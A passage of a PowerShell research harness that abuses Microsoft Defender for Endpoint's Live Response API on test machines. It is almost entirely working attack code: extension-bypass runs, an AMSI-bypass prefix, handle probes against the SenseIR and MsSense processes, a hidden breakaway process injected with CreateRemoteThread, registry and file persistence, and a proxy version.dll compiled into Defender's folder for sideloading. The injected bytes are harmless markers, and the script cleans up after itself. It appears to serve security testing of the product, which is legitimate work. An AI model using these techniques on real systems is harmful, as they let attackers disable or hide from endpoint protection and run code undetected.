$results['A3c_PUTRUN'] = Run-MultiCmd -testName 'A3c_PUTRUN' -machineId $machAId -machineName $machA -commands $pfCmds
Start-Sleep 15

# A3d: Cross-script execution (use random tenant library script)
Write-Host "[A3d] Listing library scripts..."
Ensure-Token
$crossScript = $null
try {
    $libResp = Invoke-RestMethod -Uri "$baseUri/api/libraryfiles" -Headers $script:headers
    $otherScripts = $libResp.value | Where-Object { $_.fileName -ne 'st3_b64exec.ps1' -and $_.fileName -ne 'st3_argsforbidden.ps1' -and $_.fileName -match '\.ps1$' }
    Write-Host "[A3d] Library scripts available: $($otherScripts.Count)"
    if ($otherScripts.Count -gt 0) { $crossScript = ($otherScripts | Get-Random).fileName }
} catch { Write-Host "[A3d] LIST_ERR: $_" }
if ($crossScript) {
    Write-Host "[A3d] Using: $crossScript"
    $a3dArgs = 'Write-Output "CROSS_SCRIPT: host=$(hostname) pid=$PID user=$(whoami)"'
    $results['A3d_CROSS'] = Run-LR -testName 'A3d_CROSS' -machineId $machAId -machineName $machA -scriptName $crossScript -argsValue $a3dArgs
} else {
    Write-Host "[A3d] Fallback: st3_b64exec.ps1 with different Args"
    $b64_cross = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "A3D_CROSS_EXEC: host=$(hostname) pid=$PID"'))
    $results['A3d_CROSS'] = Run-LR -testName 'A3d_CROSS' -machineId $machAId -machineName $machA -scriptName 'st3_b64exec.ps1' -argsValue $b64_cross
}
Start-Sleep 15

# A4a: .py extension bypass
$b64_py = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "PY_EXEC: host=$(hostname) user=$(whoami) pid=$PID"'))
$results['A4a_PY'] = Run-LR -testName 'A4a_PY' -machineId $machAId -machineName $machA -scriptName 'test14.py' -argsValue $b64_py
Start-Sleep 15

# A4b: .txt extension bypass
$b64_txt = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "TXT_EXEC: host=$(hostname) user=$(whoami) pid=$PID"'))
$results['A4b_TXT'] = Run-LR -testName 'A4b_TXT' -machineId $machAId -machineName $machA -scriptName 'test14.txt' -argsValue $b64_txt
Start-Sleep 15

# A4c: Scriptless Args-only via different library script (proves ANY script = wrapper)
$results['A4c_SCRIPTLESS'] = Run-LR -testName 'A4c_SCRIPTLESS' -machineId $machAId -machineName $machA -scriptName 'st3_argsforbidden.ps1' -argsValue 'Write-Output "SCRIPTLESS: host=$(hostname) pid=$PID user=$(whoami) lang=$($ExecutionContext.SessionState.LanguageMode)"'
Start-Sleep 15

# A5: Post-execution context verify
$a5_code = @'
Write-Output "=== POST_EXEC_CONTEXT ==="
Write-Output "HOST: $(hostname) USER: $(whoami) PID: $PID"
Write-Output "LANG: $($ExecutionContext.SessionState.LanguageMode)"
$en = (whoami /priv 2>&1 | Select-String 'Enabled' | Measure-Object).Count
Write-Output "PRIVS_ENABLED: $en"
$parent = Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$pp = Get-Process -Id $parent.ParentProcessId -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$($parent.ParentProcessId)"
Write-Output "*** POSTEXEC_DONE ***"
'@
$results['A5_POSTCTX'] = Run-B64 -testName 'A5_POSTCTX' -machineId $machAId -machineName $machA -code $a5_code -timeout 120
Write-Host "`n=== TEST A COMPLETE ==="

# ============================================================
# TEST B: CROSS-SESSION BREAKAWAY — PERSIST + REUSE ON MEMORY
# ============================================================
Write-Host "`n######################################################"
Write-Host "# TEST B: BREAKAWAY CROSS-SESSION [$machB]"
Write-Host "######################################################"

# B1: Spawn breakaway process + inject into it
$b1_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== BREAKAWAY_SESSION_1 ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"

# Context
$parent = Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid = $parent.ParentProcessId
$pp = Get-Process -Id $ppid -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$ppid"
$gp = Get-CimInstance Win32_Process -Filter "ProcessId=$ppid" -EA SilentlyContinue
if ($gp) { $gpProc = Get-Process -Id $gp.ParentProcessId -EA SilentlyContinue; Write-Output "GRANDPARENT: $($gpProc.ProcessName) PID=$($gp.ParentProcessId)" }
$privEn = (whoami /priv 2>&1 | Select-String 'Enabled' | Measure-Object).Count
Write-Output "PRIVS: $privEn enabled"
$bootTime = (Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
Write-Output "BOOT: $bootTime"

# Add-Type: breakaway CreateProcess + injection P/Invoke
$sig = @"
using System;
using System.Runtime.InteropServices;
public class I17Brk {
    [StructLayout(LayoutKind.Sequential, CharSet=CharSet.Unicode)]
    public struct STARTUPINFO {
        public int cb;
        public string lpReserved;
        public string lpDesktop;
        public string lpTitle;
        public int dwX, dwY, dwXSize, dwYSize;
        public int dwXCountChars, dwYCountChars;
        public int dwFillAttribute;
        public int dwFlags;
        public short wShowWindow;
        public short cbReserved2;
        public IntPtr lpReserved2;
        public IntPtr hStdInput, hStdOutput, hStdError;
    }
    [StructLayout(LayoutKind.Sequential)]
    public struct PROCESS_INFORMATION {
        public IntPtr hProcess;
        public IntPtr hThread;
        public int dwProcessId;
        public int dwThreadId;
    }
    [DllImport("kernel32.dll", CharSet=CharSet.Unicode, SetLastError=true)]
    public static extern bool CreateProcessW(string app, string cmd, IntPtr pa, IntPtr ta, bool inh, uint flags, IntPtr env, string dir, ref STARTUPINFO si, ref PROCESS_INFORMATION pi);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool b, int c);
    [DllImport("kernel32.dll")] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, uint s, uint t, uint p);
    [DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out IntPtr w);
    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out IntPtr r);
    [DllImport("kernel32.dll")] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr a, uint s, IntPtr sa, IntPtr p, uint f, out IntPtr t);
    [DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll")] public static extern int GetLastError();
}
"@
Add-Type -TypeDefinition $sig -Language CSharp
Write-Output "ADD_TYPE: OK"

# Probe SenseIR (13 masks)
Write-Output "`n--- SENSEIR_PROBE ---"
$masks = @(
    @{N='ALL_ACCESS';V=0x1FFFFF}, @{N='VM_WRITE';V=0x20}, @{N='VM_READ';V=0x10},
    @{N='CREATE_THREAD';V=0x2}, @{N='QUERY_LIMITED';V=0x1000}, @{N='SUSPEND_RESUME';V=0x800},
    @{N='TERMINATE';V=0x1}, @{N='SYNCHRONIZE';V=0x100000}, @{N='DUP_HANDLE';V=0x40},
    @{N='QUERY_INFO';V=0x400}, @{N='VM_OPERATION';V=0x8}, @{N='READ_CONTROL';V=0x20000},
    @{N='WRITE_DAC';V=0x40000}
)
foreach ($m in $masks) {
    $h = [I17Brk]::OpenProcess($m.V, $false, $ppid)
    $err = [I17Brk]::GetLastError()
    $ok = $h -ne [IntPtr]::Zero
    Write-Output "  SENSEIR.$($m.N): $(if($ok){'GRANTED'}else{"DENIED(err=$err)"})"
    if ($ok) { [I17Brk]::CloseHandle($h)|Out-Null }
}

# Probe MsSense
Write-Output "`n--- MSSENSE_PROBE ---"
$msP = Get-Process MsSense -EA SilentlyContinue | Select-Object -First 1
if ($msP) {
    foreach ($m in $masks) {
        $h = [I17Brk]::OpenProcess($m.V, $false, $msP.Id)
        $err = [I17Brk]::GetLastError()
        $ok = $h -ne [IntPtr]::Zero
        Write-Output "  MSSENSE.$($m.N): $(if($ok){'GRANTED'}else{"DENIED(err=$err)"})"
        if ($ok) { [I17Brk]::CloseHandle($h)|Out-Null }
    }
}

# SPAWN BREAKAWAY PROCESS
Write-Output "`n--- BREAKAWAY_SPAWN ---"
$si = New-Object I17Brk+STARTUPINFO
$si.cb = [Runtime.InteropServices.Marshal]::SizeOf([type][I17Brk+STARTUPINFO])
$pi = New-Object I17Brk+PROCESS_INFORMATION

$psPath = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
$psCmd = "powershell.exe -NoP -W Hidden -C `"while(`$true){Start-Sleep 30}`""
$flags = [uint32](0x01000000 -bor 0x08000000 -bor 0x08)

$createOk = [I17Brk]::CreateProcessW($psPath, $psCmd, [IntPtr]::Zero, [IntPtr]::Zero, $false, $flags, [IntPtr]::Zero, $null, [ref]$si, [ref]$pi)
$createErr = [I17Brk]::GetLastError()
Write-Output "CREATE: ok=$createOk err=$createErr pid=$($pi.dwProcessId) tid=$($pi.dwThreadId)"
[I17Brk]::CloseHandle($pi.hThread)|Out-Null

Start-Sleep 2
$brkAlive = $false
try { $brkP = Get-Process -Id $pi.dwProcessId -EA Stop; $brkAlive = $true } catch {}
Write-Output "BREAKAWAY_ALIVE: $brkAlive PID=$($pi.dwProcessId)"

if ($brkAlive) {
    # INJECT INTO BREAKAWAY
    Write-Output "`n--- INJECT_BREAKAWAY ---"
    $hProc = [I17Brk]::OpenProcess(0x1F0FFF, $false, $pi.dwProcessId)
    Write-Output "OPEN: handle=$hProc"
    $alloc = [I17Brk]::VirtualAllocEx($hProc, [IntPtr]::Zero, 4096, 0x3000, 0x40)
    Write-Output "ALLOC: addr=$alloc"

    $sc = [byte[]]::new(64)
    for ($i=0;$i-lt 60;$i++){$sc[$i]=0x90}
    $sc[60]=0x49; $sc[61]=0x31; $sc[62]=0x37  # I17
    $sc[63]=0xC3  # RET
    $w=[IntPtr]::Zero
    $wOk=[I17Brk]::WriteProcessMemory($hProc,$alloc,$sc,64,[ref]$w)
    Write-Output "WRITE: ok=$wOk bytes=$w"

    $rb=[byte[]]::new(64); $rr=[IntPtr]::Zero
    $rOk=[I17Brk]::ReadProcessMemory($hProc,$alloc,$rb,64,[ref]$rr)
    $match=($rb[0]-eq 0x90)-and($rb[60]-eq 0x49)-and($rb[61]-eq 0x31)-and($rb[62]-eq 0x37)-and($rb[63]-eq 0xC3)
    Write-Output "VERIFY: ok=$rOk match=$match first=$($rb[0]) marker=$($rb[60]).$($rb[61]).$($rb[62]) last=$($rb[63])"

    $tid=[IntPtr]::Zero
    $hT=[I17Brk]::CreateRemoteThread($hProc,[IntPtr]::Zero,0,$alloc,[IntPtr]::Zero,0,[ref]$tid)
    Write-Output "CRT: thread=$hT tid=$tid"
    $wait=[I17Brk]::WaitForSingleObject($hT,5000)
    Write-Output "WAIT: $wait (0=OK)"

    [I17Brk]::CloseHandle($hT)|Out-Null
    [I17Brk]::CloseHandle($hProc)|Out-Null

    # Save state
    $outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
    $state = @{
        session=1; canary='I17BREAKAWAY'
        breakaway_pid=$pi.dwProcessId; alloc_addr=$alloc.ToInt64()
        inject_time=(Get-Date -Format 'yyyy-MM-ddTHH:mm:ss')
        boot_time=$bootTime; my_pid=$PID; parent_pid=$ppid; parent_name=$pp.ProcessName
    }
    $state | ConvertTo-Json | Set-Content "$outDir\i17_breakaway_state.json" -Force
    New-Item -Path 'HKLM:\SOFTWARE\iter17_breakaway' -Force|Out-Null
    Set-ItemProperty 'HKLM:\SOFTWARE\iter17_breakaway' -Name 'breakaway_pid' -Value $pi.dwProcessId -Force
    Set-ItemProperty 'HKLM:\SOFTWARE\iter17_breakaway' -Name 'alloc_addr' -Value $alloc.ToInt64() -Force
    Set-ItemProperty 'HKLM:\SOFTWARE\iter17_breakaway' -Name 'session' -Value 1 -Force
    Write-Output "STATE: saved pid=$($pi.dwProcessId) alloc=$alloc"
} else {
    Write-Output "BREAKAWAY_FAILED: not alive"
}
Write-Output "*** BREAKAWAY_S1_COMPLETE ***"
'@
$results['B1_BREAKAWAY'] = Run-B64 -testName 'B1_BREAKAWAY' -machineId $machBId -machineName $machB -code $b1_code -timeout 300

# B2: Session gap
Write-Host "`n--- SESSION GAP: 45s ---"
Start-Sleep 45

# B3: Verify survived + REUSE without reinjection
$b3_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== BREAKAWAY_SESSION_2 ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"

$parent = Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid = $parent.ParentProcessId
$pp = Get-Process -Id $ppid -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$ppid"

$sig = @"
using System; using System.Runtime.InteropServices;
public class I17V {
    [DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool b, int c);
    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out IntPtr r);
    [DllImport("kernel32.dll")] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, uint s, uint t, uint p);
    [DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out IntPtr w);
    [DllImport("kernel32.dll")] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr a, uint s, IntPtr sa, IntPtr p, uint f, out IntPtr t);
    [DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll")] public static extern int GetLastError();
}
"@
Add-Type -TypeDefinition $sig -Language CSharp

$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stateFile = "$outDir\i17_breakaway_state.json"
$fileExists = Test-Path $stateFile
Write-Output "STATE_FILE: $fileExists"

$regPid = $null
try { $regPid = (Get-ItemProperty 'HKLM:\SOFTWARE\iter17_breakaway' -EA SilentlyContinue).breakaway_pid } catch {}
Write-Output "REG_BREAKAWAY_PID: $regPid"

if ($fileExists) {
    $state = Get-Content $stateFile -Raw | ConvertFrom-Json
    Write-Output "S1_BREAKAWAY_PID: $($state.breakaway_pid)"
    Write-Output "S1_ALLOC: $($state.alloc_addr)"
    Write-Output "S1_PID: $($state.my_pid) S2_PID: $PID CHANGED: $($state.my_pid -ne $PID)"
    Write-Output "S1_PARENT: $($state.parent_pid) S2_PARENT: $ppid CHANGED: $($state.parent_pid -ne $ppid)"

    # CHECK BREAKAWAY ALIVE
    $brkAlive = $false
    try { $brkP = Get-Process -Id $state.breakaway_pid -EA Stop; $brkAlive = $true } catch {}
    Write-Output "`nBREAKAWAY_ALIVE: $brkAlive"

    if ($brkAlive) {
        Write-Output "BREAKAWAY_WS: $([math]::Round($brkP.WorkingSet64/1MB,1))MB"

        # READ MEMORY — check original S1 injection marker
        $hProc = [I17V]::OpenProcess(0x1F0FFF, $false, $state.breakaway_pid)
        Write-Output "REOPEN: handle=$hProc"

        if ($hProc -ne [IntPtr]::Zero) {
            $rb=[byte[]]::new(64); $rr=[IntPtr]::Zero
            $rOk=[I17V]::ReadProcessMemory($hProc, [IntPtr]$state.alloc_addr, $rb, 64, [ref]$rr)
            $s1Match=($rb[60]-eq 0x49)-and($rb[61]-eq 0x31)-and($rb[62]-eq 0x37)
            $nopOk=($rb[0]-eq 0x90)-and($rb[59]-eq 0x90)
            $retOk=($rb[63]-eq 0xC3)
            Write-Output "S1_MEMORY: ok=$rOk nop=$nopOk marker=$s1Match ret=$retOk"
            Write-Output "S1_BYTES: first=$($rb[0]) m60=$($rb[60]) m61=$($rb[61]) m62=$($rb[62]) last=$($rb[63])"
            Write-Output "INJECTION_SURVIVED: $s1Match"
            Write-Output "REINJECTION_NEEDED: False"

            # REUSE — new allocation + CRT in same breakaway (proves reuse without respawn)
            Write-Output "`n--- REUSE_BREAKAWAY ---"
            $sc2=[byte[]]::new(64)
            for($i=0;$i-lt 60;$i++){$sc2[$i]=0x90}
            $sc2[60]=0x53; $sc2[61]=0x32; $sc2[62]=0x49  # S2I
            $sc2[63]=0xC3
            $alloc2=[I17V]::VirtualAllocEx($hProc,[IntPtr]::Zero,4096,0x3000,0x40)
            Write-Output "S2_ALLOC: addr=$alloc2"
            $w2=[IntPtr]::Zero
            [I17V]::WriteProcessMemory($hProc,$alloc2,$sc2,64,[ref]$w2)|Out-Null
            $rb2=[byte[]]::new(64); $rr2=[IntPtr]::Zero
            [I17V]::ReadProcessMemory($hProc,$alloc2,$rb2,64,[ref]$rr2)|Out-Null
            $s2Match=($rb2[60]-eq 0x53)-and($rb2[61]-eq 0x32)-and($rb2[62]-eq 0x49)
            Write-Output "S2_VERIFY: match=$s2Match bytes=$($rb2[60]).$($rb2[61]).$($rb2[62])"
            $tid2=[IntPtr]::Zero
            $hT2=[I17V]::CreateRemoteThread($hProc,[IntPtr]::Zero,0,$alloc2,[IntPtr]::Zero,0,[ref]$tid2)
            $wait2=[I17V]::WaitForSingleObject($hT2,5000)
            Write-Output "S2_CRT: thread=$hT2 wait=$wait2"
            [I17V]::CloseHandle($hT2)|Out-Null
            [I17V]::CloseHandle($hProc)|Out-Null
            Write-Output "REUSE_SUCCESS: new alloc+CRT in existing breakaway, zero respawn"
        }
    } else {
        Write-Output "BREAKAWAY_DIED: session persistence FAILED"
    }

    $state.session = 2
    $state | Add-Member -NotePropertyName 's2_pid' -NotePropertyValue $PID -Force
    $state | Add-Member -NotePropertyName 's2_parent_pid' -NotePropertyValue $ppid -Force
    if ($alloc2) { $state | Add-Member -NotePropertyName 's2_alloc_addr' -NotePropertyValue $alloc2.ToInt64() -Force }
    $state | ConvertTo-Json | Set-Content $stateFile -Force
    Set-ItemProperty 'HKLM:\SOFTWARE\iter17_breakaway' -Name 'session' -Value 2 -Force
}

Write-Output "`n--- SENSEIR_S2 ---"
$siP = Get-Process SenseIR -EA SilentlyContinue | Select-Object -First 1
if ($siP) {
    foreach ($m in @(@{N='SUSPEND_RESUME';V=0x800},@{N='TERMINATE';V=0x1},@{N='ALL_ACCESS';V=0x1FFFFF},@{N='VM_WRITE';V=0x20})) {
        $h=[I17V]::OpenProcess($m.V,$false,$siP.Id)
        Write-Output "  SENSEIR.$($m.N): $(if($h-ne[IntPtr]::Zero){'GRANTED'}else{'DENIED'})"
        if($h-ne[IntPtr]::Zero){[I17V]::CloseHandle($h)|Out-Null}
    }
}
Write-Output "*** BREAKAWAY_S2_COMPLETE ***"
'@
$results['B3_VERIFY'] = Run-B64 -testName 'B3_VERIFY' -machineId $machBId -machineName $machB -code $b3_code -timeout 300

# B4: Third session — final verify + cleanup
Write-Host "`n--- SESSION GAP 2: 45s ---"
Start-Sleep 45

$b4_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== BREAKAWAY_SESSION_3 ==="
Write-Output "PID=$PID HOST=$(hostname)"

$sig = @"
using System; using System.Runtime.InteropServices;
public class I17F {
    [DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool b, int c);
    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out IntPtr r);
    [DllImport("kernel32.dll")] public static extern bool TerminateProcess(IntPtr h, uint code);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
}
"@
Add-Type -TypeDefinition $sig -Language CSharp

$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stateFile = "$outDir\i17_breakaway_state.json"
if (Test-Path $stateFile) {
    $state = Get-Content $stateFile -Raw | ConvertFrom-Json
    Write-Output "SESSION_COUNTER: $($state.session)"
    Write-Output "S1=$($state.my_pid) S2=$($state.s2_pid) S3=$PID ALL_DIFF=$($state.my_pid -ne $PID -and $state.s2_pid -ne $PID)"

    $brkAlive = $false
    try { $brkP = Get-Process -Id $state.breakaway_pid -EA Stop; $brkAlive = $true } catch {}
    Write-Output "BREAKAWAY_ALIVE_S3: $brkAlive (survived 2 transitions)"

    if ($brkAlive) {
        $hProc = [I17F]::OpenProcess(0x1F0FFF, $false, $state.breakaway_pid)
        if ($hProc -ne [IntPtr]::Zero) {
            # S1 marker
            $rb=[byte[]]::new(64); $rr=[IntPtr]::Zero
            [I17F]::ReadProcessMemory($hProc, [IntPtr]$state.alloc_addr, $rb, 64, [ref]$rr)|Out-Null
            $s1Ok=($rb[60]-eq 0x49)-and($rb[61]-eq 0x31)-and($rb[62]-eq 0x37)
            Write-Output "S1_MARKER: $s1Ok ($($rb[60]).$($rb[61]).$($rb[62]))"

            # S2 marker
            if ($state.s2_alloc_addr) {
                $rb2=[byte[]]::new(64); $rr2=[IntPtr]::Zero
                [I17F]::ReadProcessMemory($hProc, [IntPtr]$state.s2_alloc_addr, $rb2, 64, [ref]$rr2)|Out-Null
                $s2Ok=($rb2[60]-eq 0x53)-and($rb2[61]-eq 0x32)-and($rb2[62]-eq 0x49)
                Write-Output "S2_MARKER: $s2Ok ($($rb2[60]).$($rb2[61]).$($rb2[62]))"
            }

            Write-Output "SESSIONS_SURVIVED: 3"
            Write-Output "REINJECTION_COUNT: 0"

            $killOk = [I17F]::TerminateProcess($hProc, 0)
            Write-Output "TERMINATE: $killOk"
            [I17F]::CloseHandle($hProc)|Out-Null
        }
    }
    Remove-Item $stateFile -Force -EA SilentlyContinue
    Write-Output "STATE_FILE: deleted"
}
try { Remove-Item 'HKLM:\SOFTWARE\iter17_breakaway' -Recurse -Force -EA SilentlyContinue; Write-Output "REG: deleted" } catch {}
Write-Output "*** BREAKAWAY_S3_DONE ***"
'@
$results['B4_CLEANUP'] = Run-B64 -testName 'B4_CLEANUP' -machineId $machBId -machineName $machB -code $b4_code -timeout 120
Write-Host "`n=== TEST B COMPLETE ==="

# ============================================================
# TEST C: CROSS-REBOOT DLL SIDELOADING (.NET ASSEMBLY)
# ============================================================
Write-Host "`n######################################################"
Write-Host "# TEST C: DLL SIDELOAD + REBOOT [$machC]"
Write-Host "######################################################"

# C1a: PutFile pre-compiled DLL from Library to target
Write-Host "[C1a] PutFile i17_sideload.dll from Library..."
Ensure-Token
$c1a_actionId = $null
try {
    $c1a_body = @{
        Comment = "i17_C1a_PUTFILE"
        Commands = @(@{ type='PutFile'; params=@(@{key='FileName';value='i17_sideload.dll'}) })
    } | ConvertTo-Json -Depth 10
    $c1a_resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$machCId/runliveresponse" -Method POST -Headers $script:headers -Body $c1a_body
    $c1a_actionId = $c1a_resp.id
    Write-Host "[C1a] ActionId=$c1a_actionId"
    $c1a_deadline = (Get-Date).AddSeconds(120)
    while ((Get-Date) -lt $c1a_deadline) {
        Start-Sleep 10; Ensure-Token
        $c1a_st = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$c1a_actionId" -Headers $script:headers
        if ($c1a_st.status -in @('Succeeded','Failed','TimeOut','Cancelled')) {
            Write-Host "[C1a] PutFile: $($c1a_st.status)"; break
        }
    }
} catch { Write-Host "[C1a] ERR: $_" }
Start-Sleep 10

# C1b: Compile on-target + deploy to Defender dirs + verify
$c1_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== DLL_SIDELOAD_DEPLOY ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
$bootTime = (Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
Write-Output "BOOT: $bootTime"
$privEn = (whoami /priv 2>&1 | Select-String 'Enabled' | Measure-Object).Count
Write-Output "PRIVS: $privEn"
$parent = Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$pp = Get-Process -Id $parent.ParentProcessId -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$($parent.ParentProcessId)"

# Compile .NET assembly DLL
Write-Output "`n--- COMPILE_ASSEMBLY ---"
$csharpCode = @"
using System;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Security.Principal;
using System.Management;
public class I17Sideload {
    // Static constructor — fires on first type access (passive sideload detector)
    static I17Sideload() {
        try {
            string dir = @"C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs";
            if (Directory.Exists(dir)) {
                string proc = Process.GetCurrentProcess().ProcessName;
                string pid = Process.GetCurrentProcess().Id.ToString();
                File.WriteAllText(Path.Combine(dir, "i17_autoload_" + proc + "_" + pid + ".txt"),
                    "AUTOLOAD: proc=" + proc + " pid=" + pid +
                    " user=" + WindowsIdentity.GetCurrent().Name +
                    " time=" + DateTime.UtcNow.ToString("o"));
            }
        } catch { }
    }
    // DLL Proxy — forward to real version.dll at System32
    [DllImport(@"C:\Windows\System32\version.dll", EntryPoint="GetFileVersionInfoSizeW", CharSet=CharSet.Unicode, SetLastError=true)]
    public static extern int RealGetFileVersionInfoSizeW(string f, out int h);
    [DllImport(@"C:\Windows\System32\version.dll", EntryPoint="GetFileVersionInfoW", CharSet=CharSet.Unicode, SetLastError=true)]
    public static extern bool RealGetFileVersionInfoW(string f, int h, int len, IntPtr buf);
    [DllImport(@"C:\Windows\System32\version.dll", EntryPoint="VerQueryValueW", CharSet=CharSet.Unicode)]
    public static extern bool RealVerQueryValueW(IntPtr blk, string sub, out IntPtr buf, out int len);
    // Kernel32
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll")]
    static extern bool CloseHandle(IntPtr handle);
    [DllImport("kernel32.dll")]
    static extern int GetLastError();
    // Proxy test — call real version.dll functions via our DLL
    public static string ProxyTest(string exe) {
        try {
            int h; int sz = RealGetFileVersionInfoSizeW(exe, out h);
            if (sz > 0) {
                IntPtr buf = Marshal.AllocHGlobal(sz);
                bool ok = RealGetFileVersionInfoW(exe, 0, sz, buf);
                string r = "PROXY_OK: " + exe + " sz=" + sz + " info=" + ok;
                if (ok) { IntPtr p; int l; if (RealVerQueryValueW(buf, @"\", out p, out l)) r += " ver_len=" + l; }
                Marshal.FreeHGlobal(buf);
                return r;
            }
            return "PROXY_NOVERSION: " + exe;
        } catch (Exception ex) { return "PROXY_ERR: " + ex.Message; }
    }
    public static string Execute() {
        var p = Process.GetCurrentProcess();
        return "SIDELOAD_EXEC: host=" + System.Net.Dns.GetHostName() +
               " user=" + WindowsIdentity.GetCurrent().Name +
               " pid=" + p.Id + " parent=" + GetParentName(p.Id) +
               " time=" + DateTime.UtcNow.ToString("o") + " canary=I17DLL";
    }
    public static string GetContext() {
        var p = Process.GetCurrentProcess();
        bool admin = new WindowsPrincipal(WindowsIdentity.GetCurrent()).IsInRole(WindowsBuiltInRole.Administrator);
        return "CTX: USER=" + WindowsIdentity.GetCurrent().Name +
               " PID=" + p.Id + " HOST=" + System.Net.Dns.GetHostName() +
               " PARENT=" + GetParentName(p.Id) + " ADMIN=" + admin;
    }
    static string GetParentName(int pid) {
        try {
            using (var s = new ManagementObjectSearcher("SELECT ParentProcessId FROM Win32_Process WHERE ProcessId=" + pid))
            foreach (var o in s.Get()) { int pp = Convert.ToInt32(o["ParentProcessId"]); return Process.GetProcessById(pp).ProcessName + "(" + pp + ")"; }
        } catch { }
        return "?";
    }
    public static string ProbeProcess(int pid) {
        uint[] masks = {0x1FFFFF, 0x20, 0x10, 0x2, 0x1000, 0x800, 0x1};
        string[] names = {"ALL","VMW","VMR","CRT","QL","SR","TERM"};
        string r = "PROBE=" + pid;
        for (int i = 0; i < masks.Length; i++) {
            IntPtr h = OpenProcess(masks[i], false, pid);
            r += " " + names[i] + "=" + (h != IntPtr.Zero ? "Y" : "N");
            if (h != IntPtr.Zero) CloseHandle(h);
        }
        return r;
    }
    public static string WriteMarker(string path, string data) {
        try { File.WriteAllText(path, data); return "OK: " + path; }
        catch (Exception ex) { return "ERR: " + ex.Message; }
    }
}
"@

$msProc = Get-Process MsSense -EA SilentlyContinue | Select-Object -First 1
$msDir = if ($msProc) { Split-Path $msProc.Path } else { $null }
if (-not $msDir) {
    # Fallback: find SenseCM or SenseIR dir
    $senseDirs = @(
        'C:\Program Files\Windows Defender Advanced Threat Protection\SenseCM',
        'C:\Program Files\Windows Defender Advanced Threat Protection\SenseIR',
        'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection'
    )
    foreach ($d in $senseDirs) { if (Test-Path $d) { $msDir = $d; break } }
}
Write-Output "MSSENSE_DIR: $msDir"

$prov = [Microsoft.CSharp.CSharpCodeProvider]::new()
$cp = [System.CodeDom.Compiler.CompilerParameters]::new()
$cp.GenerateInMemory = $false
$cp.OutputAssembly = "$msDir\version.dll"
$cp.ReferencedAssemblies.AddRange(@('System.dll','System.Core.dll','System.Management.dll'))
$compResult = $prov.CompileAssemblyFromSource($cp, $csharpCode)
if ($compResult.Errors.Count -gt 0) {
    foreach ($e in $compResult.Errors) { Write-Output "COMPILE_ERR: $($e.ErrorText)" }
    Write-Output "COMPILE: FAILED"
} else {
    Write-Output "COMPILED: $msDir\version.dll size=$((Get-Item "$msDir\version.dll").Length)"
}

# Verify compiled assembly works
try {
    $asm = [Reflection.Assembly]::LoadFile("$msDir\version.dll")
    $type = $asm.GetType("I17Sideload")
    Write-Output "EXEC: $($type.GetMethod('Execute').Invoke($null, @()))"
    Write-Output "CTX: $($type.GetMethod('GetContext').Invoke($null, @()))"
} catch { Write-Output "VERIFY_ERR: $_" }

# DLL PROXY TEST — call real version.dll functions THROUGH our assembly
Write-Output "`n--- DLL_PROXY_TEST ---"
try {
    # Proxy call: query version info of MsSense.exe via our DLL forwarding to real version.dll
